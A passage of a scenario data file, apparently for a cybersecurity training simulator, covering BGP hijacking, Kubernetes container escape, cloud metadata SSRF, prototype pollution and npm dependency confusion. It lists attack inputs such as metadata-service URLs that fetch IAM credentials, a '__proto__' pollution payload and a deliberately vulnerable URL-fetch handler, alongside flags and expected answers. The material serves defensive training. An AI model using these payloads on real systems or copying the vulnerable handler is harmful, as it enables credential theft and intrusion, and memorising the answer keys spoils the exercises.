      packetHexOrSummary:
        'BGP UPDATE: NLRI 192.0.2.0/24 AS_PATH [64599, 64500] NEXT_HOP 198.51.100.9',
      sourceCodeSnippet:
        'router bgp 65001\n bgp rpki server tcp 10.0.1.10 port 3323\n neighbor 198.51.100.9 route-map RPKI-FILTER in',
    },
    nodes: [
      { id: 'edge-waf', label: 'BGP Border Router', role: 'AS65001 Edge' },
      { id: 'auth-gateway', label: 'RPKI Validator', role: 'ROA Cache' },
      { id: 'app-cluster', label: 'Campus DHCP', role: 'Access Switch' },
      { id: 'core-vault', label: 'Transit Core', role: 'Backbone' },
    ],
    redAttacks: [
      { id: 'recon_scan', label: 'BGP Looking Glass Recon', mitre: 'T1590', cost: 15, damage: 10, targetNode: 'edge-waf' },
      { id: 'craft_exploit', label: 'Rogue DHCP Offer Flood', mitre: 'T1557', cost: 30, damage: 22, targetNode: 'app-cluster' },
      { id: 'escalate_privileges', label: 'BGP Prefix Hijack', mitre: 'T1557', cost: 40, damage: 28, targetNode: 'core-vault' },
    ],
    blueDefenses: [
      { id: 'deploy_waf', label: 'Enforce RPKI ROA Filter', cost: 25, mitigation: 'deploy_waf' },
      { id: 'enable_rate_limit', label: 'Enable DHCP Snooping', cost: 20, mitigation: 'enable_rate_limit' },
      { id: 'patch_endpoint', label: 'Drop Rogue AS64599', cost: 40, mitigation: 'patch_endpoint' },
    ],
  },

  // 11. Container Escape & K8s RBAC Abuse
  {
    id: 'k8s-container-escape',
    label: 'K8s Container Escape',
    domainTag: 'Cloud/DevSecOps',
    scenarioType: 'arena-battle',
    category: 'cloud',
    difficulty: 'advanced',
    mitreId: 'T1611',
    cweId: 'CWE-250',
    cvssScore: 9.0,
    cvssVector: 'AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:H',
    title: 'Container Escape & K8s RBAC Abuse',
    description:
      'Red Team exploits a privileged pod with hostPath mount and cluster-admin ServiceAccount while Blue Team enforces Pod Security Standards.',
    solutionHint: 'Revoke cluster-admin bindings and enforce Restricted PodSecurity admission.',
    forensicArtifacts: {
      siemLogs: [
        '[K8S-AUDIT] Pod dev-debug created with privileged:true and hostPath:/var/run/docker.sock',
        '[FALCO] Container escaped namespace via nsenter --target 1 --mount',
      ],
      packetHexOrSummary:
        'POST /api/v1/namespaces/default/pods | Authorization: Bearer sa-ci-deployer',
      sourceCodeSnippet:
        'securityContext:\n  privileged: false\n  allowPrivilegeEscalation: false\n  capabilities:\n    drop: ["ALL"]',
    },
    nodes: [
      { id: 'edge-waf', label: 'Ingress Controller', role: 'NGINX K8s' },
      { id: 'auth-gateway', label: 'Kube-API Server', role: 'RBAC / OIDC' },
      { id: 'app-cluster', label: 'Worker Node Pool', role: 'Containerd' },
      { id: 'core-vault', label: 'Etcd & Secrets', role: 'Cluster State' },
    ],
    redAttacks: [
      { id: 'recon_scan', label: 'Enumerate SA Token', mitre: 'T1552.007', cost: 15, damage: 10, targetNode: 'auth-gateway' },
      { id: 'craft_exploit', label: 'Mount hostPath Socket', mitre: 'T1611', cost: 30, damage: 24, targetNode: 'app-cluster' },
      { id: 'escalate_privileges', label: 'Dump Etcd Secrets', mitre: 'T1555', cost: 40, damage: 30, targetNode: 'core-vault' },
    ],
    blueDefenses: [
      { id: 'deploy_waf', label: 'Enforce Restricted PSS', cost: 25, mitigation: 'deploy_waf' },
      { id: 'enable_rate_limit', label: 'Revoke ClusterRoleBinding', cost: 20, mitigation: 'enable_rate_limit' },
      { id: 'patch_endpoint', label: 'Isolate Compromised Pod', cost: 40, mitigation: 'patch_endpoint' },
    ],
  },

  // 12. Cloud Metadata SSRF & IAM Role Escalation
  {
    id: 'cloud-metadata-ssrf',
    label: 'Cloud Metadata SSRF',
    domainTag: 'Cloud/DevSecOps',
    scenarioType: 'attack-lab',
    category: 'cloud',
    difficulty: 'advanced',
    mitreId: 'T1552.005',
    cweId: 'CWE-918',
    cvssScore: 9.3,
    cvssVector: 'AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:N',
    title: 'Cloud Metadata SSRF & IAM Role Escalation',
    description:
      'Abuse a server-side URL previewer to pivot into AWS IMDSv1 (`169.254.169.254`) and extract temporary IAM Admin credentials.',
    solutionHint: 'Query http://169.254.169.254/latest/meta-data/iam/security-credentials/admin-role.',
    targetEndpoint: 'GET /api/v1/preview?url=...',
    vulnerableRequestSample: 'GET /api/v1/preview?url=https://docs.cybersim.edu',
    simulatedTargetResponse:
      'HTTP/1.1 200 OK\n{"AccessKeyId":"ASIA...","SecretAccessKey":"...","Flag":"CYBERSIM{IMDSV1_IAM_ESCALATION}"}',
    expectedPayloadPattern: '169\\.254\\.169\\.254',
    flag: 'CYBERSIM{IMDSV1_IAM_ESCALATION}',
    objectives: [
      'Probe `/api/v1/preview?url=` to reach the link-local IMDS endpoint',
      'Enumerate the attached IAM instance profile role name',
      'Retrieve temporary credentials and enforce IMDSv2 HopLimit=1',
    ],
    forensicArtifacts: {
      siemLogs: [
        '[CLOUDTRAIL] AssumeRole / GetCallerIdentity from instance i-0a9f221 via unexpected IP',
        '[APP] Outbound fetch to http://169.254.169.254/latest/meta-data/ returned 200',
      ],
      packetHexOrSummary:
        'GET http://169.254.169.254/latest/meta-data/iam/security-credentials/ HTTP/1.1 (no X-aws-ec2-metadata-token header)',
      sourceCodeSnippet:
        'app.get("/api/v1/preview", async (req, res) => {\n  const r = await fetch(req.query.url);\n  res.send(await r.text());\n});',
    },
    stages: [
      {
        title: 'Stage 1: Reach IMDSv1 Root',
        objective: 'Point the `url` parameter to `http://169.254.169.254/latest/meta-data/`.',
        expectedPattern: '169\\.254\\.169\\.254/latest/meta-data',
        simulatedResponse: 'ami-id\nhostname\niam/\nlocal-ipv4',
        hint: 'Submit `http://169.254.169.254/latest/meta-data/`.',
        xp: 25,
      },
      {
        title: 'Stage 2: Enumerate IAM Role',
        objective: 'Query `/iam/security-credentials/` to discover the attached IAM role.',
        expectedPattern: 'iam/security-credentials',
        simulatedResponse: 'cybersim-ec2-admin-role',
        hint: 'Append `iam/security-credentials/` to the metadata URL.',
        xp: 50,
      },
      {
        title: 'Stage 3: Extract Temporary STS Keys',
        objective: 'Fetch `/iam/security-credentials/cybersim-ec2-admin-role` to capture the flag.',
        expectedPattern: 'cybersim-ec2-admin-role',
        simulatedResponse:
          '{"Code":"Success","AccessKeyId":"ASIACYBERSIM001","Flag":"CYBERSIM{IMDSV1_IAM_ESCALATION}"}',
        hint: 'Query `http://169.254.169.254/latest/meta-data/iam/security-credentials/cybersim-ec2-admin-role`.',
        xp: 75,
      },
    ],
    remediationCheck: {
      title: 'Blue Team Patch: Require IMDSv2 Tokens',
      prompt: 'Write the AWS EC2 metadata configuration enforcing IMDSv2 (`HttpTokens: required`).',
      placeholder: 'HttpTokens=required, HttpPutResponseHopLimit=1',
      expectedPattern: '(HttpTokens.*required|imds.*v2)',
      successMessage: 'Verified! Requiring IMDSv2 session tokens blocks stateless SSRF.',
    },
  },

  // 13. Prototype Pollution Gadget Guard
  {
    id: 'prototype-pollution-guard',
    label: 'Prototype Pollution Guard',
    domainTag: 'AppSec',
    scenarioType: 'wasm-code',
    category: 'web',
    difficulty: 'intermediate',
    mitreId: 'T1055',
    cweId: 'CWE-1321',
    cvssScore: 8.2,
    cvssVector: 'AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:H/A:H',
    title: 'Prototype Pollution Gadget Guard',
    description:
      'Harden safeMerge(target, source) inside the Wasm sandbox so `__proto__`, `constructor`, and `prototype` keys cannot pollute Object.prototype.',
    solutionHint: 'Skip any key in ["__proto__", "constructor", "prototype"] and check Object.prototype.hasOwnProperty.call(source, key).',
    forensicArtifacts: {
      siemLogs: [
        '[NODE-APP] Unexpected Object.prototype.isAdmin === true detected after JSON merge',
      ],
      packetHexOrSummary:
        'PATCH /api/v1/profile | Body: {"__proto__":{"isAdmin":true}}',
      sourceCodeSnippet:
        'function safeMerge(target, source) {\n  for (const k in source) { target[k] = source[k]; }\n  return target;\n}',
    },
    starterCode: `function safeMerge(target, source) {\n  // Block __proto__, constructor, prototype\n  for (const key of Object.keys(source)) {\n    target[key] = source[key];\n  }\n  return target;\n}`,
    benignTests: [`safeMerge({ role: 'user' }, { theme: 'dark' }).theme === 'dark'`],
    adversarialTests: [
      `(() => { const p = JSON.parse('{"__proto__":{"polluted":true}}'); safeMerge({}, p); return ({}).polluted !== true; })()`,
      `(() => { safeMerge({}, { constructor: { prototype: { hacked: true } } }); return ({}).hacked !== true; })()`,
    ],
  },

  // 14. Supply Chain Dependency Confusion
  {
    id: 'supply-chain-dep-confusion',
    label: 'Supply Chain Confusion',
    domainTag: 'Cloud/DevSecOps',
    scenarioType: 'arena-battle',
    category: 'cloud',
    difficulty: 'advanced',
    mitreId: 'T1195.002',
    cweId: 'CWE-494',
    cvssScore: 9.4,
    cvssVector: 'AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:H/A:H',
    title: 'Supply Chain Dependency Confusion Arena',
    description:
      'Red Team publishes a higher-semver malicious package on public npm matching an internal scope while Blue Team locks `.npmrc` registries and verifies SBOM hashes.',
    solutionHint: 'Pin scoped registry rules in .npmrc and enforce lockfile integrity verification in CI.',
    forensicArtifacts: {
      siemLogs: [
        '[CI-RUNNER] postinstall script in @corp/auth-utils@99.0.0 attempted DNS exfil of $NPM_TOKEN',
      ],
      packetHexOrSummary:
        'GET https://registry.npmjs.org/@corp%2fauth-utils -> resolved v99.0.0 instead of private registry',
      sourceCodeSnippet:
        '@corp:registry=https://npm.internal.corp/\nalways-auth=true\nignore-scripts=true',
    },
    nodes: [
      { id: 'edge-waf', label: 'Public Registry Proxy', role: 'Upstream Cache' },
      { id: 'auth-gateway', label: 'CI/CD Pipeline', role: 'GitHub Runner' },
      { id: 'app-cluster', label: 'Build Artifacts', role: 'SBOM & Images' },
      { id: 'core-vault', label: 'Signing KMS', role: 'Cosign Keys' },
    ],
    redAttacks: [
      { id: 'recon_scan', label: 'Scrape package.json Names', mitre: 'T1592', cost: 15, damage: 10, targetNode: 'edge-waf' },
      { id: 'craft_exploit', label: 'Publish v99.0.0 Typosquat', mitre: 'T1195.002', cost: 30, damage: 24, targetNode: 'auth-gateway' },
      { id: 'escalate_privileges', label: 'Steal CI Signing Secrets', mitre: 'T1552', cost: 40, damage: 28, targetNode: 'core-vault' },
    ],
    blueDefenses: [
      { id: 'deploy_waf', label: 'Scope Private Registry', cost: 25, mitigation: 'deploy_waf' },
      { id: 'enable_rate_limit', label: 'Enable --ignore-scripts', cost: 20, mitigation: 'enable_rate_limit' },
      { id: 'patch_endpoint', label: 'Verify SBOM & Lockfile', cost: 40, mitigation: 'patch_endpoint' },
    ],
  },

  // 15. Zero-Trust IAM & Honeypot Trap (Network Range)
  {
    id: 'zt-iam-honeypot-range',
    label: 'Zero-Trust IAM & Honeypot',
    domainTag: 'Cloud/DevSecOps',
    scenarioType: 'network-range',
    category: 'cloud',
    difficulty: 'intermediate',
    mitreId: 'T1078',
    cweId: 'CWE-287',
    cvssScore: 8.9,
    cvssVector: 'AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:N',
    title: 'Zero-Trust IAM & Honeypot Trap',
    description:
      'Defend a Zero-Trust topology using a VPN Concentrator, Identity Provider (IAM/IdP) Wasm JWT Guard, Deception Honeypot Canary, and SIEM collector.',
    solutionHint:
      'Keep Wasm DPI active on iam-idp and honeypot, and verify Architecture Posture >= 80% while blocking incoming exploit waves.',
    forensicArtifacts: {
      siemLogs: [
        '[CANARY] Deception Honeypot detected lateral SMB probe from 203.0.113.50',
        '[IAM-IDP] Rejected forged JWT with alg:"none" from external WAN',
      ],
      packetHexOrSummary:
        'POST /oauth/token HTTP/1.1 | Authorization: Bearer eyJhbGciOiJub25lIn0...',
      sourceCodeSnippet: WASM_DPI_TEMPLATES.find((t) => t.id === 'iam-jwt-guard')?.code || '',
    },
    rangeNodes: [
      createHardwareNode('attacker', 70, 170, { id: 'n-att', hostname: 'kali-wan-01', ip: '203.0.113.50' }),
      createHardwareNode('vpn-gateway', 270, 170, { id: 'n-vpn', hostname: 'vpn-gw-01', ip: '10.10.2.1' }),
      createHardwareNode('firewall', 470, 170, { id: 'n-fw', hostname: 'zt-ngfw-01', ip: '10.10.3.1' }),
      createHardwareNode('iam-idp', 690, 90, {
        id: 'n-idp',
        hostname: 'iam-idp-01',
        ip: '10.10.30.10',
        wasmActive: true,
        wasmScript: WASM_DPI_TEMPLATES.find((t) => t.id === 'iam-jwt-guard')?.code,
      }),
      createHardwareNode('honeypot', 690, 260, {
        id: 'n-trap',
        hostname: 'canary-trap-01',
        ip: '10.10.10.250',
        wasmActive: true,
        wasmScript: WASM_DPI_TEMPLATES.find((t) => t.id === 'honeypot-canary')?.code,
      }),
      createHardwareNode('siem', 900, 170, { id: 'n-siem', hostname: 'soc-siem-01', ip: '10.10.99.10' }),
    ],
    rangeLinks: [
      { id: 'l1', srcNodeId: 'n-att', srcPort: 'eth0', dstNodeId: 'n-vpn', dstPort: 'wan0', medium: 'fiber', bandwidth: '10Gbps', latencyMs: 8 },
      { id: 'l2', srcNodeId: 'n-vpn', srcPort: 'tunnel0', dstNodeId: 'n-fw', dstPort: 'untrust0', medium: 'encrypted-vpn', bandwidth: '10Gbps', latencyMs: 3 },
      { id: 'l3', srcNodeId: 'n-fw', srcPort: 'trust0', dstNodeId: 'n-idp', dstPort: 'eth0', medium: 'fiber', bandwidth: '10Gbps', latencyMs: 1 },
      { id: 'l4', srcNodeId: 'n-fw', srcPort: 'mgmt0', dstNodeId: 'n-trap', dstPort: 'decoy0', medium: 'ethernet', bandwidth: '1Gbps', latencyMs: 1 },
      { id: 'l5', srcNodeId: 'n-trap', srcPort: 'decoy0', dstNodeId: 'n-siem', dstPort: 'eth0', medium: 'ethernet', bandwidth: '1Gbps', latencyMs: 1 },
    ],
    wasmScripts: {
      'n-idp': WASM_DPI_TEMPLATES.find((t) => t.id === 'iam-jwt-guard')?.code || '',
      'n-trap': WASM_DPI_TEMPLATES.find((t) => t.id === 'honeypot-canary')?.code || '',
    },
    winConditions: {
      minPostureScore: 80,
      maxCompromisedNodes: 0,
      requiredBlockedAttacks: 2,
    },
  },

  // 16. Perimeter SSRF & SQLi Wasm Hardening (Network Range)
  {
    id: 'perimeter-ssrf-sqli-wasm-range',
    label: 'Perimeter SSRF & SQLi Wasm',
    domainTag: 'Web/API',
    scenarioType: 'network-range',
    category: 'web',
    difficulty: 'advanced',
    mitreId: 'T1190',
    cweId: 'CWE-918',
    cvssScore: 9.3,
    cvssVector: 'AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:N',
    title: 'Perimeter SSRF & SQLi Wasm Hardening',
    description:
      'Harden a 3-tier DMZ fronted by an L7 Load Balancer, Edge WAF, and NGFW using custom QuickJS Wasm DPI scripts to block SQLi, SSRF, and SYN floods.',
    solutionHint:
      'Enable Wasm DPI on the WAF (SSRF/SQLi) and Load Balancer (Rate Limiter), then launch the 4-PDU attack wave.',
    forensicArtifacts: {
      siemLogs: [
        '[WAF] Incoming SQLI & IMDSv1 SSRF probes from 203.0.113.50 targeting app-prod-01',
      ],
      packetHexOrSummary:
        'GET /api/v1/preview?url=http://169.254.169.254/latest/meta-data/ HTTP/1.1',
      sourceCodeSnippet: WASM_DPI_TEMPLATES.find((t) => t.id === 'ssrf-imds')?.code || '',
    },
    rangeNodes: [
      createHardwareNode('attacker', 60, 175, { id: 'n-att', hostname: 'kali-red-01', ip: '203.0.113.50' }),
      createHardwareNode('load-balancer', 250, 175, {
        id: 'n-lb',
        hostname: 'lb-vip-01',
        ip: '10.0.4.10',
        wasmActive: true,
        wasmScript: WASM_DPI_TEMPLATES.find((t) => t.id === 'lb-rate-limiter')?.code,
      }),
      createHardwareNode('waf', 450, 175, {
        id: 'n-waf',
        hostname: 'edge-waf-01',
        ip: '10.0.5.10',
        wasmActive: true,
        wasmScript: WASM_DPI_TEMPLATES.find((t) => t.id === 'ssrf-imds')?.code,
      }),
      createHardwareNode('web-server', 660, 100, { id: 'n-web', hostname: 'app-prod-01', ip: '10.0.10.20' }),
      createHardwareNode('database', 870, 100, { id: 'n-db', hostname: 'db-vault-01', ip: '10.0.20.50' }),
      createHardwareNode('siem', 660, 265, { id: 'n-siem', hostname: 'siem-soc-01', ip: '10.0.99.10' }),
    ],
    rangeLinks: [
      { id: 'l1', srcNodeId: 'n-att', srcPort: 'eth0', dstNodeId: 'n-lb', dstPort: 'vip0', medium: 'fiber', bandwidth: '10Gbps', latencyMs: 10 },
      { id: 'l2', srcNodeId: 'n-lb', srcPort: 'pool0', dstNodeId: 'n-waf', dstPort: 'in0', medium: 'fiber', bandwidth: '10Gbps', latencyMs: 2 },
      { id: 'l3', srcNodeId: 'n-waf', srcPort: 'out0', dstNodeId: 'n-web', dstPort: 'eth0', medium: 'ethernet', bandwidth: '10Gbps', latencyMs: 1 },
      { id: 'l4', srcNodeId: 'n-web', srcPort: 'eth0', dstNodeId: 'n-db', dstPort: 'eth0', medium: 'encrypted-vpn', bandwidth: '10Gbps', latencyMs: 2 },
      { id: 'l5', srcNodeId: 'n-waf', srcPort: 'out0', dstNodeId: 'n-siem', dstPort: 'eth0', medium: 'ethernet', bandwidth: '1Gbps', latencyMs: 1 },
    ],
    wasmScripts: {
      'n-lb': WASM_DPI_TEMPLATES.find((t) => t.id === 'lb-rate-limiter')?.code || '',
      'n-waf': WASM_DPI_TEMPLATES.find((t) => t.id === 'ssrf-imds')?.code || '',
    },
    winConditions: {
      minPostureScore: 75,
      maxCompromisedNodes: 0,
      requiredBlockedAttacks: 2,
    },
  },
];
